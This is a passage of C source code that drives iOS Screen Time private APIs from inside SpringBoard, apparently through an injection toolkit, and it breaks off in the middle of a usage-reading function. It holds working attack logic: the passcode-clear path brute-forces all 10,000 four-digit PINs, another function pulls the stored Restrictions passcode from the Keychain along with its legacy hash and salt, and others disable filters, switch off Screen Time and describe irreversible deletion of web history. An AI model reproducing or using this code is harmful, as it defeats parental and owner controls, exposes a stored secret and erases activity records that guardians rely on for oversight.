    char autoFound[8] = {0};
    if (!currentPin || !currentPin[0]) {
        if (!passcodeSet) {
            st_set_error(errorOut, errorOutLen,
                         "could not read whether a passcode is set; "
                         "nothing changed");
            return false;
        }
        // No entered current passcode: auto-try 0000-9999 on this
        // clear path, then clear below when one matches.
        int tried = 0;
        int foundRet = st_auto_find_current_pin(
            settings, autoFound, sizeof(autoFound), &tried,
            errorOut, errorOutLen);
        if (foundRet != 1) {
            log_user("[SCREENTIME] Passcode clear refused: auto "
                     "search did not find the current passcode "
                     "(%d tries). Nothing changed.\n", tried);
            memset(autoFound, 0, sizeof(autoFound));
            return false;
        }
        if (foundPinOut && foundPinLen)
            snprintf(foundPinOut, foundPinLen, "%s", autoFound);
    } else {
        // State unreadable (both < 0): keep the old behaviour of
        // letting the verify below be the judge for an entered PIN.
        int verified = st_verify_pin(settings, currentPin,
                                     errorOut, errorOutLen);
        if (verified != 1) {
            if (verified == 0)
                st_set_error(errorOut, errorOutLen,
                             "current passcode did not verify; "
                             "nothing changed");
            log_user("[SCREENTIME] Passcode clear refused: current "
                     "passcode not verified. Nothing changed.\n");
            return false;
        }
        if (foundPinOut && foundPinLen)
            snprintf(foundPinOut, foundPinLen, "%s", currentPin);
    }
    memset(autoFound, 0, sizeof(autoFound));
    int ret = st_call_bool_error(settings, "clearPasscodeWithError:", 0,
                                 false, errorOut, errorOutLen);
    if (ret != 1) {
        // Older private-service clear is also synchronous; try it and
        // report which path worked (never silently).
        printf("[SCREENTIME] diag: clearPasscodeWithError failed (%s); "
               "trying STPrivateServiceClient clearRestrictionsPasscode\n",
               (errorOut && errorOut[0]) ? errorOut : "?");
        uint64_t priv = st_new_client("STPrivateServiceClient");
        ret = priv ? st_call_bool_error(
                         priv, "clearRestrictionsPasscodeWithError:", 0,
                         false, errorOut, errorOutLen)
                   : -1;
        if (ret == 1)
            log_user("[SCREENTIME] Passcode cleared via private service "
                     "(new settings service refused).\n");
    }
    if (ret != 1) {
        log_user("[SCREENTIME] Passcode clear failed: %s\n",
                 (errorOut && errorOut[0]) ? errorOut : "unknown error");
        return false;
    }
    ScreenTimeSettingsState after;
    sb_screentime_read_state_in_session(&after);
    bool ok = after.passcodeSet == 0 && after.newPasscodeConfigured != 1;
    log_user("[SCREENTIME] Passcode clear %s (readback passcodeSet=%s).\n",
             ok ? "confirmed" : "UNCONFIRMED", st_yn(after.passcodeSet));
    if (!ok)
        st_set_error(errorOut, errorOutLen,
                     "clear returned success but readback still shows a "
                     "passcode; check in Settings");
    return ok;
}

bool sb_screentime_set_enabled_in_session(bool enabled, char *errorOut,
                                          size_t errorOutLen)
{
    ScreenTimeSettingsState before;
    sb_screentime_read_state_in_session(&before);
    st_dlopen_core();
    uint64_t state = st_new_client("STManagementState");
    if (!state) {
        st_set_error(errorOut, errorOutLen, "STManagementState unavailable");
        return false;
    }
    int ret = st_call_bool_error(state, "setScreenTimeEnabled:error:",
                                 enabled ? 1 : 0, true,
                                 errorOut, errorOutLen);
    if (ret != 1) {
        log_user("[SCREENTIME] setScreenTimeEnabled:%d failed: %s\n",
                 enabled, (errorOut && errorOut[0]) ? errorOut : "?");
        return false;
    }
    ScreenTimeSettingsState after;
    sb_screentime_read_state_in_session(&after);
    bool ok = after.enabled == (enabled ? 1 : 0);
    log_user("[SCREENTIME] Screen Time %s (was %s, readback %s).\n",
             enabled ? "enabled" : "disabled", st_yn(before.enabled),
             st_yn(after.enabled));
    if (!ok)
        st_set_error(errorOut, errorOutLen,
                     "write returned success but readback disagrees");
    return ok;
}

static bool st_set_bool_setting(const char *sel, bool enabled,
                                const char *label,
                                char *errorOut, size_t errorOutLen)
{
    uint64_t settings = st_settings_client_started();
    if (!settings) {
        st_set_error(errorOut, errorOutLen,
                     "ScreenTimeSettingsServiceClient unavailable");
        return false;
    }
    int ret = st_call_bool_error(settings, sel, enabled ? 1 : 0, true,
                                 errorOut, errorOutLen);
    if (ret != 1) {
        log_user("[SCREENTIME] %s %s failed: %s\n", label,
                 enabled ? "on" : "off",
                 (errorOut && errorOut[0]) ? errorOut : "?");
        return false;
    }
    ScreenTimeSettingsState after;
    sb_screentime_read_state_in_session(&after);
    log_user("[SCREENTIME] %s set %s. %s\n", label,
             enabled ? "on" : "off", after.summary);
    return true;
}

bool sb_screentime_set_app_website_activity_in_session(bool enabled,
                                                       char *errorOut,
                                                       size_t errorOutLen)
{
    bool ok = st_set_bool_setting("setAppAndWebsiteActivityEnabled:error:",
                                  enabled, "App & Website Activity",
                                  errorOut, errorOutLen);
    if (ok) {
        ScreenTimeSettingsState after;
        sb_screentime_read_state_in_session(&after);
        if (after.appWebsiteActivity != (enabled ? 1 : 0)) {
            st_set_error(errorOut, errorOutLen,
                         "write returned success but readback disagrees");
            return false;
        }
    }
    return ok;
}

bool sb_screentime_set_share_across_devices_in_session(bool enabled,
                                                       char *errorOut,
                                                       size_t errorOutLen)
{
    // State enum, not BOOL: measured readback share=2 for on
    // (2026-12-30), so on=2 / off=0, verified by readback.
    uint64_t settings = st_settings_client_started();
    if (!settings) {
        st_set_error(errorOut, errorOutLen,
                     "ScreenTimeSettingsServiceClient unavailable");
        return false;
    }
    int ret = st_call_bool_error(settings,
        "setShareAcrossDevicesState:error:", enabled ? 2 : 0, true,
        errorOut, errorOutLen);
    if (ret != 1) {
        log_user("[SCREENTIME] Share across devices %s failed: %s\n",
                 enabled ? "on" : "off",
                 (errorOut && errorOut[0]) ? errorOut : "?");
        return false;
    }
    ScreenTimeSettingsState after;
    sb_screentime_read_state_in_session(&after);
    bool ok = after.shareAcrossDevices == (enabled ? 2 : 0);
    printf("[SCREENTIME] diag: share write=%d readback=%ld verdict=%s\n",
           enabled ? 2 : 0, after.shareAcrossDevices,
           ok ? "ok" : "MISMATCH");
    if (!ok)
        st_set_error(errorOut, errorOutLen,
                     "share write returned success but readback disagrees");
    return ok;
}

bool sb_screentime_set_communication_safety_in_session(bool enabled,
                                                       char *errorOut,
                                                       size_t errorOutLen)
{
    bool ok = st_set_bool_setting("setCommunicationSafetyEnabled:error:",
                               enabled, "Communication safety",
                               errorOut, errorOutLen);
    if (ok) {
        ScreenTimeSettingsState after;
        sb_screentime_read_state_in_session(&after);
        if (after.communicationSafety != (enabled ? 1 : 0)) {
            st_set_error(errorOut, errorOutLen,
                         "write returned success but readback disagrees");
            return false;
        }
    }
    return ok;
}

bool sb_screentime_set_web_filter_state_in_session(unsigned long long state,
                                                   char *errorOut,
                                                   size_t errorOutLen)
{
    uint64_t settings = st_settings_client_started();
    if (!settings) {
        st_set_error(errorOut, errorOutLen,
                     "ScreenTimeSettingsServiceClient unavailable");
        return false;
    }
    int ret = st_call_bool_error(settings, "setWebFilterState:error:",
                                 state, true, errorOut, errorOutLen);
    if (ret != 1) {
        log_user("[SCREENTIME] setWebFilterState:%llu failed: %s\n", state,
                 (errorOut && errorOut[0]) ? errorOut : "?");
        return false;
    }
    ScreenTimeSettingsState after;
    sb_screentime_read_state_in_session(&after);
    log_user("[SCREENTIME] Web filter state set to %llu. %s\n", state,
             after.summary);
    return true;
}

bool sb_screentime_block_test_apps_in_session(bool blocked)
{
    uint64_t cls = r_class("SBScreenTimeTestRecipe");
    if (!r_is_objc_ptr(cls) ||
        !r_responds(cls, "_setApplicationBundleIdentifiers:blockedForScreenTimeExpiration:")) {
        log_user("[SCREENTIME] SBScreenTimeTestRecipe missing; nothing changed.\n");
        return false;
    }
    // The recipe's default identifier set (Calendar/Safari/Calculator/
    // Messages/Maps/FaceTime in 24A446), resolved in-process.
    uint64_t recipe = r_msg2_main(cls, "alloc", 0, 0, 0, 0);
    recipe = r_is_objc_ptr(recipe) ? r_msg2_main(recipe, "init", 0, 0, 0, 0) : 0;
    uint64_t identifiers = r_is_objc_ptr(recipe) &&
                           r_responds(recipe, "_defaultIdentifiers")
        ? r_msg2_main(recipe, "_defaultIdentifiers", 0, 0, 0, 0) : 0;
    printf("[SCREENTIME] diag: test recipe identifiers=0x%llx count=%llu\n",
           (unsigned long long)identifiers,
           (unsigned long long)sbis_count_of(identifiers, "count"));
    if (!r_is_objc_ptr(identifiers)) {
        log_user("[SCREENTIME] Default identifiers unavailable; nothing changed.\n");
        return false;
    }
    r_msg2_main(cls,
        "_setApplicationBundleIdentifiers:blockedForScreenTimeExpiration:",
        identifiers, blocked ? 1 : 0, 0, 0);
    log_user("[SCREENTIME] SpringBoard test override %s for the default "
             "app set. This is not real Screen Time state; a respring "
             "clears it.\n", blocked ? "BLOCKED" : "unblocked");
    return true;
}

int sb_screentime_verify_passcode_in_session(const char *pin,
                                             char *resultOut,
                                             size_t resultOutLen)
{
    if (!pin || !pin[0]) {
        st_set_error(resultOut, resultOutLen, "no passcode entered");
        return -1;
    }
    uint64_t settings = st_settings_client_started();
    if (!settings) {
        st_set_error(resultOut, resultOutLen,
                     "ScreenTimeSettingsServiceClient unavailable");
        return -1;
    }
    char err[256] = {0};
    int ret = st_verify_pin(settings, pin, err, sizeof(err));
    // Attempt status (failure count / next attempt allowed) has no
    // synchronous route in 24A446: the client API is
    // fetchPINAttemptStatus: (completion block), the old private API
    // is likewise block-based, and the daemon's synchronous
    // fetchPINAuthenticationAttemptStatusForUser:error: takes an
    // opaque Swift XPC parameter remotecall cannot construct. The
    // daemon error above is where a timeout surfaces; say so plainly.
    const char *attemptNote =
        "Attempt count / timeout end: not readable (block-only client "
        "API in 24A446; see audit).";
    if (resultOut && resultOutLen) {
        if (ret == 1)
            snprintf(resultOut, resultOutLen,
                     "Passcode matches the current Screen Time passcode. %s",
                     attemptNote);
        else if (ret == 0)
            snprintf(resultOut, resultOutLen,
                     "Passcode does NOT match.%s%s %s",
                     err[0] ? " Daemon: " : "", err, attemptNote);
        else
            snprintf(resultOut, resultOutLen,
                     "Could not verify: %s %s",
                     err[0] ? err : "unknown error", attemptNote);
    }
    log_user("[SCREENTIME] Passcode verify: %s.\n",
             ret == 1 ? "match" : (ret == 0 ? "mismatch" : "unknown"));
    return ret;
}

// Hex-encode a remote NSData (bounded). Returns bytes written.
static size_t st_data_hex(uint64_t data, char *out, size_t outLen)
{
    if (!out || outLen < 3) return 0;
    out[0] = '\0';
    if (!r_is_objc_ptr(data) || !r_responds(data, "length") ||
        !r_responds(data, "bytes"))
        return 0;
    uint64_t len = r_msg2_main(data, "length", 0, 0, 0, 0);
    uint64_t bytes = r_msg2_main(data, "bytes", 0, 0, 0, 0);
    if (!len || len > 256 || !bytes) return 0;
    unsigned char buf[256];
    if (!remote_read(bytes, buf, len)) return 0;
    size_t w = 0;
    for (uint64_t i = 0; i < len && w + 2 < outLen; i++)
        w += (size_t)snprintf(out + w, outLen - w, "%02x", buf[i]);
    return w;
}

// Direct SecItemCopyMatching for the legacy Restrictions keychain item
// (service "ParentalControls", account "user"; query shape from the
// 24A446 _keychainPasswordForRestrictions disassembly: class/account/
// service/return-data, no access group). That getter swallows the
// OSStatus, so a missing item (-25300), a missing entitlement
// (-34018) and an auth failure (-25293) all read as "(none found)".
// This probe reports the status per access group (default, then
// SpringBoard's two keychain-access-groups from its 24A446
// entitlements: "apple", "com.apple.preferences") so one measurement
// separates "item does not exist" from "cannot read it". The value
// itself is only copied into the caller's buffer, never logged.
// kSec* constant values are the stable public CFString values.
static int st_keychain_probe(const char *accessGroup, char *stored,
                             size_t storedLen)
{
    uint64_t dictCls = r_class("NSMutableDictionary");
    uint64_t numCls = r_class("NSNumber");
    if (!r_is_objc_ptr(dictCls) || !r_is_objc_ptr(numCls)) return -1;
    uint64_t query = r_msg2_main(dictCls, "dictionary", 0, 0, 0, 0);
    if (!r_is_objc_ptr(query)) return -1;
    struct { const char *key; const char *value; } pairs[] = {
        { "class", "genp" },          // kSecClass / generic password
        { "acct", "user" },           // kSecAttrAccount
        { "svce", "ParentalControls" }, // kSecAttrService
        { "m_Limit", "m_LimitOne" },  // kSecMatchLimit / One
    };
    for (size_t i = 0; i < sizeof(pairs) / sizeof(pairs[0]); i++) {
        uint64_t v = r_nsstr_retained(pairs[i].value);
        if (r_is_objc_ptr(v)) {
            sbis_dict_set(query, pairs[i].key, v);
            r_msg2(v, "release", 0, 0, 0, 0);
        }
    }
    if (accessGroup) {
        uint64_t v = r_nsstr_retained(accessGroup);
        if (r_is_objc_ptr(v)) {
            sbis_dict_set(query, "agrp", v); // kSecAttrAccessGroup
            r_msg2(v, "release", 0, 0, 0, 0);
        }
    }
    uint64_t yes = r_msg2_main(numCls, "numberWithBool:", 1, 0, 0, 0);
    if (r_is_objc_ptr(yes)) sbis_dict_set(query, "r_Data", yes);
    uint64_t slot = r_dlsym_call(R_TIMEOUT, "calloc", 1, 8,
                                 0, 0, 0, 0, 0, 0);
    if (!slot) return -1;
    // Sentinel: r_dlsym_call returns 0 when the name is not in the
    // local shared cache (measured 2026-12-30: SecItemCopyMatching),
    // which is indistinguishable from OSStatus 0. Pre-fill the out
    // slot; a real call overwrites it (data or NULL), a failed call
    // leaves the sentinel and is reported as -999, never as success.
    uint64_t sentinel = 0x5ec17e57c0ffee11ULL;
    remote_write(slot, &sentinel, sizeof(sentinel));
    uint64_t secSym = st_host_sym(
        "/System/Library/Frameworks/Security.framework/Security",
        "SecItemCopyMatching");
    int status = -999;
    if (secSym) {
        status = (int)(int32_t)st_call_addr(secSym,
            "SecItemCopyMatching", query, slot, 0, 0, 0, 0, 0, 0);
    } else {
        printf("[SCREENTIME] diag: keychain direct: host resolve of "
               "SecItemCopyMatching failed (dlopen/dlsym)\n");
    }
    uint64_t data = remote_read64(slot);
    if (data == sentinel) { data = 0; status = -999; }
    r_dlsym_call(R_TIMEOUT, "free", slot, 0, 0, 0, 0, 0, 0, 0);
    if (status == 0 && r_is_objc_ptr(data) && stored && storedLen > 1 &&
        r_responds(data, "length") && r_responds(data, "bytes")) {
        uint64_t len = r_msg2_main(data, "length", 0, 0, 0, 0);
        uint64_t bytes = r_msg2_main(data, "bytes", 0, 0, 0, 0);
        if (len && len < storedLen && bytes &&
            remote_read(bytes, stored, len))
            stored[len] = '\0';
        else
            stored[0] = '\0';
    }
    if (r_is_objc_ptr(data))
        r_dlsym_call(R_TIMEOUT, "CFRelease", data, 0, 0, 0, 0, 0, 0, 0);
    printf("[SCREENTIME] diag: keychain direct group=%s status=%d "
           "(value not logged)\n",
           accessGroup ? accessGroup : "(default)", status);
    return status;
}

bool sb_screentime_read_stored_passcode_in_session(char *resultOut,
                                                   size_t resultOutLen)
{
    if (!resultOut || !resultOutLen) return false;
    resultOut[0] = '\0';
    // SettingsFoundation is LC_LOAD_DYLIB-linked into SpringBoard
    // (24A446); dlopen anyway so a missing class is a reported
    // outcome, not a crash. Class methods confirmed in the extracted
    // SettingsFoundation binary.
    uint64_t path = r_alloc_str(
        "/System/Library/PrivateFrameworks/SettingsFoundation.framework/"
        "SettingsFoundation");
    if (path) {
        r_dlsym_call(R_TIMEOUT, "dlopen", path, 2 /* RTLD_NOW */,
                     0, 0, 0, 0, 0, 0);
        r_free(path);
    }
    // SecItemCopyMatching was measured missing from the local
    // shared cache (2026-12-31 log: status=-999 on every group),
    // so the direct probe never ran. Load Security.framework into
    // SpringBoard first and log whether the symbol resolves after.
    {
        uint64_t secPath = r_alloc_str(
            "/System/Library/Frameworks/Security.framework/Security");
        uint64_t secHandle = secPath
            ? r_dlsym_call(R_TIMEOUT, "dlopen", secPath, 2, 0, 0, 0, 0, 0, 0)
            : 0;
        if (secPath) r_free(secPath);
        printf("[SCREENTIME] diag: dlopen Security handle=0x%llx\n",
               (unsigned long long)secHandle);
    }
    uint64_t cls = r_class("SFRestrictionsPasscodeController");
    if (!r_is_objc_ptr(cls)) {
        st_set_error(resultOut, resultOutLen,
                     "SFRestrictionsPasscodeController unavailable in "
                     "SpringBoard");
        return false;
    }
    char stored[64] = {0};
    bool haveStored = false;
    if (r_responds(cls, "_keychainPasswordForRestrictions")) {
        uint64_t pw = r_msg2_main(cls, "_keychainPasswordForRestrictions",
                                  0, 0, 0, 0);
        if (r_is_objc_ptr(pw) && r_last_main_ok())
            haveStored = r_read_nsstring(pw, stored, sizeof(stored));
        printf("[SCREENTIME] diag: keychain passcode present=%d "
               "length=%zu (value not logged)\n",
               haveStored, strlen(stored));
    }
    // The stock getter swallows the OSStatus; probe directly so a
    // missing item is told apart from an unreadable one, and so an
    // item under SpringBoard's second access group is still found.
    int kcStatus[3] = { -1, -1, -1 };
    const char *kcGroups[3] = { NULL, "apple", "com.apple.preferences" };
    for (int i = 0; i < 3; i++) {
        char probe[64] = {0};
        kcStatus[i] = st_keychain_probe(kcGroups[i], probe,
                                        sizeof(probe));
        if (!haveStored && kcStatus[i] == 0 && probe[0]) {
            snprintf(stored, sizeof(stored), "%s", probe);
            haveStored = true;
        }
        memset(probe, 0, sizeof(probe));
    }
    char hashHex[600] = {0}, saltHex[600] = {0};
    bool haveHash = false, haveSalt = false;
    int legacyPresent = -1;
    if (r_responds(cls, "hasHashAndSaltLegacyPassword")) {
        uint64_t has = r_msg2_main(cls, "hasHashAndSaltLegacyPassword",
                                   0, 0, 0, 0);
        legacyPresent = (int)(has & 1);
        printf("[SCREENTIME] diag: legacy hash+salt present=%d\n",
               legacyPresent);
    }
    if (r_responds(cls, "hashForHashAndSaltLegacyRestrictions")) {
        uint64_t h = r_msg2_main(cls,
            "hashForHashAndSaltLegacyRestrictions", 0, 0, 0, 0);
        haveHash = st_data_hex(h, hashHex, sizeof(hashHex)) > 0;
        if (!haveHash && r_is_objc_ptr(h) && r_responds(h, "description")) {
            uint64_t d = r_msg2_main(h, "description", 0, 0, 0, 0);
            if (r_is_objc_ptr(d))
                haveHash = r_read_nsstring(d, hashHex, sizeof(hashHex));
        }
    }
    if (r_responds(cls, "saltForHashAndSaltLegacyRestrictions")) {
        uint64_t sdata = r_msg2_main(cls,
            "saltForHashAndSaltLegacyRestrictions", 0, 0, 0, 0);
        haveSalt = st_data_hex(sdata, saltHex, sizeof(saltHex)) > 0;
        if (!haveSalt && r_is_objc_ptr(sdata) &&
            r_responds(sdata, "description")) {
            uint64_t d = r_msg2_main(sdata, "description", 0, 0, 0, 0);
            if (r_is_objc_ptr(d))
                haveSalt = r_read_nsstring(d, saltHex, sizeof(saltHex));
        }
    }
    // Cross-check the stored value once against the daemon so the UI
    // can label it current vs stale legacy. One verification of this
    // device's own stored value; no guessing, no recovery search.
    int verified = -1;
    if (haveStored) {
        uint64_t settings = st_settings_client_started();
        char err[256] = {0};
        if (settings) verified = st_verify_pin(settings, stored,
                                               err, sizeof(err));
        printf("[SCREENTIME] diag: stored passcode verify=%d\n", verified);
    }
    // Daemon truth for comparison: a passcode can be set in the
    // daemon (passcodeSet=1 measured 2026-12-30) while both legacy
    // stores are empty, because the modern Screen Time flow writes
    // only daemon/CoreData state; the Keychain item and the legacy
    // hash are written by the old Restrictions path
    // (SFRestrictionsPasscodeController setPIN:) and migration.
    char pcErr[256] = {0};
    int passcodeSet = st_read_bool_retry("STPrivateServiceClient",
        "isRestrictionsPasscodeSetWithError:", pcErr, sizeof(pcErr));
    printf("[SCREENTIME] diag: stored verdict passcodeSet=%d "
           "keychainStatus default=%d apple=%d preferences=%d "
           "legacyPresent=%d haveStored=%d haveHash=%d haveSalt=%d\n",
           passcodeSet, kcStatus[0], kcStatus[1], kcStatus[2],
           legacyPresent, haveStored, haveHash, haveSalt);
    snprintf(resultOut, resultOutLen,
             "Stored passcode (Keychain, this device only): %s%s. "
             "Legacy hash: %s. Legacy salt: %s. "
             "Diag: passcodeSet=%s, keychain status default=%d "
             "apple=%d preferences=%d (-25300 = no such item, "
             "-34018 = missing entitlement), legacy present=%s. "
             "Shown in memory only; not logged or saved unless you "
             "explicitly export it.",
             haveStored ? stored : "(none found)",
             haveStored ? (verified == 1
                               ? " (verified: matches current passcode)"
                               : (verified == 0
                                      ? " (does NOT match current "
                                        "passcode; stale legacy value)"
                                      : " (match unverified)"))
                        : "",
             haveHash ? hashHex : "(none)",
             haveSalt ? saltHex : "(none)",
             st_yn(passcodeSet), kcStatus[0], kcStatus[1],
             kcStatus[2], st_yn(legacyPresent));
    memset(stored, 0, sizeof(stored));
    log_user("[SCREENTIME] Stored passcode read: present=%s, "
             "legacyHash=%s, legacySalt=%s, verified=%s. "
             "Value shown on screen only; not logged or saved at read "
             "time (explicit export button only).\n",
             haveStored ? "yes" : "no", haveHash ? "yes" : "no",
             haveSalt ? "yes" : "no", st_yn(verified));
    // A completed read is success even when nothing is stored;
    // returning false made the run report 'did not apply' and retry.
    return true;
}

// Screen Time activity log (user request 2026-12-30 15:24 JST; audit
// sweep/audit-screentime-activity.md). Facts from the 24A446 binaries:
//   - The activity log is not one file. Raw events live in Biome
//     streams (AppUsage/WebUsage/Notification) plus the legacy CoreDuet
//     knowledge store (/app/usage etc., ScreenTimeAgent.plist tombstone
//     LaunchEvents); UsageTrackingAgent owns them and aggregates on
//     demand. STUsage/STUsageBlock CoreData is a synced aggregate cache
//     the daemon recomputes, so editing it would be overwritten.
//   - Reads have synchronous client APIs (below, three routes). The
//     UsageTrackingAgent.private route checks
//     com.apple.private.usage-tracking / family-controls, neither of
//     which SpringBoard.app holds (543 entitlements checked); the
//     in-process Biome query and the ScreenTimeCore data source may
//     still answer. Each route reports its own verdict; none is
//     silently substituted for another.
//   - Web/media history deletion IS reachable: STPrivateServiceClient
//     deleteAllWebHistoryForApplication:completionHandler: talks to
//     ScreenTimeAgent.private (SpringBoard is a stock client) and its
//     wrapper block nil-checks the captured handler (disassembly), so
//     a nil handler is a safe fire-and-forget; the result is verified
//     by reading again. There is no re-import API: deletion cannot be
//     undone, the backup file is a record only.
//   - App-usage history deletion/rewrite is NOT reachable: the only
//     daemon reset (resetDeviceActivityDataWithReplyHandler:) needs a
//     reply block remotecall cannot construct plus the private
//     entitlement SpringBoard lacks, there is no client wrapper, no
//     API rewrites usage numbers, and SpringBoard's Biome writer
//     entitlement covers only three unrelated streams, not AppUsage.
//     No button is offered for it; the section says why.

static uint64_t st_dlopen_usage(void)
{
    uint64_t path = r_alloc_str(
        "/System/Library/PrivateFrameworks/UsageTracking.framework/UsageTracking");
    uint64_t handle = path
        ? r_dlsym_call(R_TIMEOUT, "dlopen", path, 2 /* RTLD_NOW */, 0, 0, 0, 0, 0, 0)
        : 0;
    if (path) r_free(path);
    printf("[STACTIVITY] diag: dlopen UsageTracking handle=0x%llx\n",
           (unsigned long long)handle);
    return handle;
}

// NSDateInterval covering the last `days` days, built in SpringBoard.
static uint64_t st_recent_interval(double days)
{
    uint64_t dateCls = r_class("NSDate");
    if (!r_is_objc_ptr(dateCls)) return 0;
    uint64_t now = r_msg2_main(dateCls, "date", 0, 0, 0, 0);
    if (!r_is_objc_ptr(now)) return 0;
    double delta = -days * 86400.0;
    uint64_t start = r_msg2_main_raw(now, "dateByAddingTimeInterval:",
                                     &delta, sizeof(delta),
                                     NULL, 0, NULL, 0, NULL, 0);
    if (!r_is_objc_ptr(start)) return 0;
    uint64_t intervalCls = r_class("NSDateInterval");
    if (!r_is_objc_ptr(intervalCls)) return 0;
    uint64_t interval = r_msg2_main(intervalCls, "alloc", 0, 0, 0, 0);
    interval = r_is_objc_ptr(interval)
        ? r_msg2_main(interval, "initWithStartDate:endDate:",
                      start, now, 0, 0) : 0;
    return r_is_objc_ptr(interval) ? interval : 0;
}

// Object-returning synchronous method with more than four arguments
// (fetchUsage.../queryForApplications:...), via NSInvocation built in
// SpringBoard. args are raw 8-byte slots (object pointers or the
// NSError** slot). Returns the object (not retained) or 0.
static uint64_t st_invoke_obj_args(uint64_t target, const char *selName,
                                   const uint64_t *args, int argCount)
{
    if (!r_is_objc_ptr(target) || !r_responds(target, selName)) {
        printf("[STACTIVITY] diag: %s unavailable\n", selName);
        return 0;
    }
    uint64_t sel = r_sel(selName);
    uint64_t signature = sel
        ? r_msg2_main(target, "methodSignatureForSelector:", sel, 0, 0, 0) : 0;
    if (!r_is_objc_ptr(signature)) return 0;
    uint64_t reported = r_msg2_main(signature, "numberOfArguments", 0, 0, 0, 0);
    if (reported < (uint64_t)(argCount + 2)) {
        printf("[STACTIVITY] diag: %s reports %llu args, need %d\n",
               selName, (unsigned long long)reported, argCount + 2);
        return 0;
    }
    uint64_t invCls = r_class("NSInvocation");
    uint64_t invocation = r_is_objc_ptr(invCls)
        ? r_msg2_main(invCls, "invocationWithMethodSignature:",
                      signature, 0, 0, 0) : 0;
    if (!r_is_objc_ptr(invocation)) return 0;
    uint64_t retained = r_msg2_main(invocation, "retain", 0, 0, 0, 0);
    if (r_is_objc_ptr(retained)) invocation = retained;
    r_msg2_main(invocation, "setTarget:", target, 0, 0, 0);
    r_msg2_main(invocation, "setSelector:", sel, 0, 0, 0);
    for (int i = 0; i < argCount; i++) {
        uint64_t buf = r_dlsym_call(R_TIMEOUT, "malloc", 8, 0, 0, 0, 0, 0, 0, 0);
        if (!buf) {
            r_msg2(invocation, "release", 0, 0, 0, 0);
            return 0;
        }
        remote_write64(buf, args[i]);
        r_msg2(invocation, "setArgument:atIndex:", buf, (uint64_t)(i + 2), 0, 0);
        r_free(buf);
    }
    r_msg2_main(invocation, "retainArguments", 0, 0, 0, 0);
    r_msg2_main(invocation, "invoke", 0, 0, 0, 0);
    bool completed = r_last_main_ok();
    uint64_t ret = 0;
    uint64_t retBuf = r_dlsym_call(R_TIMEOUT, "malloc", 8, 0, 0, 0, 0, 0, 0, 0);
    if (retBuf) {
        remote_write64(retBuf, 0);
        r_msg2(invocation, "getReturnValue:", retBuf, 0, 0, 0);
        ret = remote_read64(retBuf);
        r_free(retBuf);
    }
    r_msg2(invocation, "release", 0, 0, 0, 0);
    printf("[STACTIVITY] diag: %s ret=0x%llx completed=%d\n", selName,
           (unsigned long long)ret, completed);
    if (!completed) return 0;
    return r_is_objc_ptr(ret) ? ret : 0;
}

// One-line summary of a usage result object: class plus, when present,
// the screenTime/totalUsageTime double and a truncated description.
static void st_describe_usage(uint64_t obj, char *out, size_t outLen)
{
    if (!out || !outLen) return;
    out[0] = '\0';
    if (!r_is_objc_ptr(obj)) {
        snprintf(out, outLen, "(nil)");
        return;
    }
    char cls[96] = {0};
    sbis_class_name(obj, cls, sizeof(cls));
    double seconds = -1;
    const char *secondsSel = NULL;
    if (r_responds(obj, "screenTime")) secondsSel = "screenTime";
    else if (r_responds(obj, "totalUsageTime")) secondsSel = "totalUsageTime";
    if (secondsSel) {
        double v = -1;
        if (r_msg2_main_struct_ret(obj, secondsSel, &v, sizeof(v),
                                   NULL, 0, NULL, 0, NULL, 0, NULL, 0))
            seconds = v;
    }
    char desc[512] = {0};
    if (r_responds(obj, "description")) {
        uint64_t d = r_msg2_main(obj, "description", 0, 0, 0, 0);
        if (r_is_objc_ptr(d)) r_read_nsstring(d, desc, sizeof(desc));
    }
    for (char *p = desc; *p; p++) if (*p == '\n' || *p == '\r') *p = ' ';
    if (seconds >= 0)
        snprintf(out, outLen, "%s screenTime=%.0fs %s",
                 cls[0] ? cls : "?", seconds, desc);
    else
        snprintf(out, outLen, "%s %s", cls[0] ? cls : "?", desc);
}

bool sb_screentime_activity_read_in_session(char *resultOut,
                                            size_t resultOutLen)
{
    if (!resultOut || !resultOutLen) return false;
    resultOut[0] = '\0';
    st_dlopen_core();
    st_dlopen_usage();
    uint64_t interval = st_recent_interval(1.0);
    uint64_t week = st_recent_interval(7.0);
    char routeA[640] = {0}, routeB[640] = {0}, routeC[640] = {0};
    int answered = 0;

    // Route A: UsageTrackingAgent.private synchronous wrapper.
    {
        uint64_t reporter = st_new_client("USUsageReporter");
        char err[256] = {0};
        uint64_t slot = st_err_slot();
        uint64_t args[5] = {0, 0, 0, interval, slot};
        uint64_t ret = reporter
            ? st_invoke_obj_args(reporter,
                  "fetchUsageForApplications:webDomains:categories:interval:error:",
                  args, 5) : 0;
        bool hasError = st_err_read(slot, err, sizeof(err));
        st_err_free(slot);
        if (ret && !hasError) {
            answered++;
            char sum[512] = {0};
            st_describe_usage(ret, sum, sizeof(sum));
            snprintf(routeA, sizeof(routeA), "A daemon-private: %s", sum);
        } else {
            snprintf(routeA, sizeof(routeA),
                     "A daemon-private: no answer (%s)",
                     err[0] ? err : "nil result");
        }
        printf("[STACTIVITY] diag: routeA %s\n", routeA);
    }
    // Route B: in-process Biome/CoreDuet aggregation.
    {
        uint64_t querying = st_new_client("USUsageQuerying");
        char err[256] = {0};
        uint64_t slot = st_err_slot();
        uint64_t args[7] = {0, 0, 0, 0, 0, interval, slot};
        uint64_t ret = querying
            ? st_invoke_obj_args(querying,
                  "queryForApplications:exemptApplications:webDomains:"
                  "exemptWebDomains:categories:interval:error:",
                  args, 7) : 0;
        bool hasError = st_err_read(slot, err, sizeof(err));
        st_err_free(slot);
        if (ret && !hasError) {
            answered++;
            char sum[512] = {0};
            st_describe_usage(ret, sum, sizeof(sum));
            snprintf(routeB, sizeof(routeB), "B in-process: %s", sum);
        } else {
            snprintf(routeB, sizeof(routeB),
                     "B in-process: no answer (%s)",
                     err[0] ? err : "nil result");
        }
        printf("[STACTIVITY] diag: routeB %s\n", routeB);
    }
    // Route C: ScreenTimeCore data source (bundle list + weekly total).
    {
        uint64_t cls = r_class("STDeviceActivityDataSourceInterface");
        char err[256] = {0};
        uint64_t bundles = 0, weekly = 0;
        if (r_is_objc_ptr(cls) &&
            r_responds(cls, "allLocallyUsedBundleIdentifiers"))
            bundles = r_msg2_main(cls, "allLocallyUsedBundleIdentifiers",
                                  0, 0, 0, 0);
        if (r_is_objc_ptr(cls) &&
            r_responds(cls, "totalWeeklyUsageDuringDateInterval:userAltDSID:error:")) {
            uint64_t slot = st_err_slot();
            weekly = r_msg2_main(cls,
                "totalWeeklyUsageDuringDateInterval:userAltDSID:error:",
                week, 0, slot, 0);
            st_err_read(slot, err, sizeof(err));
            st_err_free(slot);
